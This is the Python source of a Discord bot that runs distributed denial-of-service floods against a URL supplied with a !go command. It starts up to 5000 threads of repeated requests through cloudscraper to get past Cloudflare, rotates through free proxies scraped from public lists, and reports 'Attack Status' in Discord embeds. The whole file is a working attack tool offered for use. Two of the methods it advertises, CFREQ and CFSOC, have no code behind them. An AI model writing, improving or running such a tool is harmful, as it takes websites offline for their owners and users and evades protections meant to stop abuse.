import discord
from discord.ext import commands
import asyncio
import threading
import requests
import cloudscraper
import datetime
import time
import random
import sys
from urllib.parse import urlparse


# Bot setup
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)


token = input(" join token : ") 

# Global variables
proxies = []
ua = []

def countdown(t):
    until = datetime.datetime.now() + datetime.timedelta(seconds=int(t))
    while True:
        if (until - datetime.datetime.now()).total_seconds() > 0:
            sys.stdout.write(f"\rAttack status => {str((until - datetime.datetime.now()).total_seconds())} sec left")
            sys.stdout.flush()
        else:
            sys.stdout.write("\rAttack Done!\n")
            sys.stdout.flush()
            return

def get_proxies():
    global proxies
    try:
        # Get SOCKS5 proxies
        r1 = requests.get("https://api.proxyscrape.com/?request=displayproxies&proxytype=socks5&timeout=10000&country=all").text
        r2 = requests.get("https://www.proxy-list.download/api/v1/get?type=socks5").text
        # Get HTTP proxies
        r3 = requests.get("https://api.proxyscrape.com/?request=displayproxies&proxytype=http&timeout=10000&country=all").text
        r4 = requests.get("https://www.proxy-list.download/api/v1/get?type=http").text
        
        all_proxies = r1 + r2 + r3 + r4
        proxies = [p.strip() for p in all_proxies.split('\n') if p.strip()]
        return True
    except:
        return False

def LaunchCFB(url, th, t):
    until = datetime.datetime.now() + datetime.timedelta(seconds=int(t))
    for _ in range(int(th)):
        try:
            thd = threading.Thread(target=AttackCFB, args=(url, until))
            thd.start()
        except:
            pass

def AttackCFB(url, until_datetime):
    scraper = cloudscraper.create_scraper()
    while (until_datetime - datetime.datetime.now()).total_seconds() > 0:
        try:
            scraper.get(url, timeout=15)
            scraper.get(url, timeout=15)
        except:
            pass

def LaunchPXCFB(url, th, t):
    until = datetime.datetime.now() + datetime.timedelta(seconds=int(t))
    for _ in range(int(th)):
        try:
            thd = threading.Thread(target=AttackPXCFB, args=(url, until))
            thd.start()
        except:
            pass

def AttackPXCFB(url, until_datetime):
    scraper = cloudscraper.create_scraper()
    while (until_datetime - datetime.datetime.now()).total_seconds() > 0:
        try:
            if proxies:
                proxy = {
                    'http': 'http://' + str(random.choice(proxies)),
                    'https': 'http://' + str(random.choice(proxies)),
                }
                scraper.get(url, proxies=proxy, timeout=15)
                scraper.get(url, proxies=proxy, timeout=15)
            else:
                scraper.get(url, timeout=15)
        except:
            pass

def load_user_agents():
    global ua
    user_agents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
    ]
    ua = user_agents

@bot.event
async def on_ready():
    print(f'Bot {bot.user} is ready!')
    load_user_agents()

@bot.command()
async def go(ctx, url: str, threads: int, time_seconds: int):
    if not url.startswith(('http://', 'https://')):
        await ctx.send("❌ Please provide a valid URL with http:// or https://")
        return
    
    if threads > 5000:
        await ctx.send("❌ Threads cannot exceed 5000")
        return
    
    if time_seconds > 3600:
        await ctx.send("❌ Time cannot exceed 3600 seconds (1 hour)")
        return
    
    # Send initial message
    embed = discord.Embed(
        title="🚀 bods BBoS Attack Started",
        color=0x00ff00,
        timestamp=datetime.datetime.now()
    )
    embed.add_field(name="🌐 Target", value=f"`{url}`", inline=False)
    embed.add_field(name="🧵 Threads", value=f"`{threads}`", inline=True)
    embed.add_field(name="⏱️ Time", value=f"`{time_seconds}s`", inline=True)
    embed.add_field(name="🛡️ Method", value="`CFB + PXCFB`", inline=True)
    embed.set_footer(text="bods BBoS - Cloudflare Bypass")
    
    message = await ctx.send(embed=embed)
    
    # Load proxies
    proxy_status = get_proxies()
    proxy_count = len(proxies) if proxies else 0
    
    # Update embed with proxy info
    embed.add_field(name="🔁 Proxies Loaded", value=f"`{proxy_count}`", inline=True)
    await message.edit(embed=embed)
    
    # Start attacks
    try:
        # Start countdown in background
        countdown_thread = threading.Thread(target=countdown, args=(time_seconds,))
        countdown_thread.start()
        
        # Launch both CFB and PXCFB attacks
        LaunchCFB(url, threads // 2, time_seconds)
        LaunchPXCFB(url, threads // 2, time_seconds)
        
        # Update message during attack
        start_time = datetime.datetime.now()
        while (datetime.datetime.now() - start_time).seconds < time_seconds:
            elapsed = (datetime.datetime.now() - start_time).seconds
            remaining = time_seconds - elapsed
            
            embed.set_field_at(3, name="⏱️ Time", value=f"`{remaining}s remaining`", inline=True)
            embed.set_field_at(4, name="🛡️ Method", value="`CFB + PXCFB 🔥`", inline=True)
            embed.color = 0xffa500  # Orange during attack
            
            await message.edit(embed=embed)
            await asyncio.sleep(5)
        
        # Attack completed
        embed.color = 0x00ff00  # Green when done
        embed.set_field_at(3, name="⏱️ Time", value="`Completed ✅`", inline=True)
        embed.set_field_at(4, name="🛡️ Status", value="`Attack Finished 🎯`", inline=True)
        embed.title = "✅ bods BBoS Attack Completed"
        
        await message.edit(embed=embed)
        
    except Exception as e:
        embed.color = 0xff0000  # Red on error
        embed.add_field(name="❌ Error", value=f"`{str(e)}`", inline=False)
        embed.title = "❌ bods BBoS Attack Failed"
        await message.edit(embed=embed)

@bot.command()
async def methods(ctx):
    embed = discord.Embed(
        title="🛡️ bods  - Available Methods",
        color=0x0099ff,
        description="Cloudflare Bypass Methods"
    )
    embed.add_field(
        name="CFB Methods",
        value="```"
              "CFB      - Basic Cloudflare Bypass\n"
              "PXCFB    - CFB with Proxy Rotation\n"
              "CFREQ    - Advanced CF Bypass (Request)\n"
              "CFSOC    - Advanced CF Bypass (Socket)\n"
              "```",
        inline=False
    )
    embed.add_field(
        name="Usage",
        value="```!go <url> <threads> <time>```\nExample: `!go https://example.com 1000 60`",
        inline=False
    )
    await ctx.send(embed=embed)

@bot.command()
async def proxyinfo(ctx):
    proxy_count = len(proxies) if proxies else 0
    embed = discord.Embed(
        title="🔁 Proxy Information",
        color=0x0099ff
    )
    embed.add_field(name="Loaded Proxies", value=f"`{proxy_count}`", inline=True)
    embed.add_field(name="Last Update", value=f"<t:{int(time.time())}:R>", inline=True)
    
    if proxies:
        sample_proxies = "\n".join(proxies[:5])
        embed.add_field(name="Sample Proxies", value=f"```{sample_proxies}```", inline=False)
    
    await ctx.send(embed=embed)

# Run the bot
if __name__ == "__main__":
    bot.run(token)
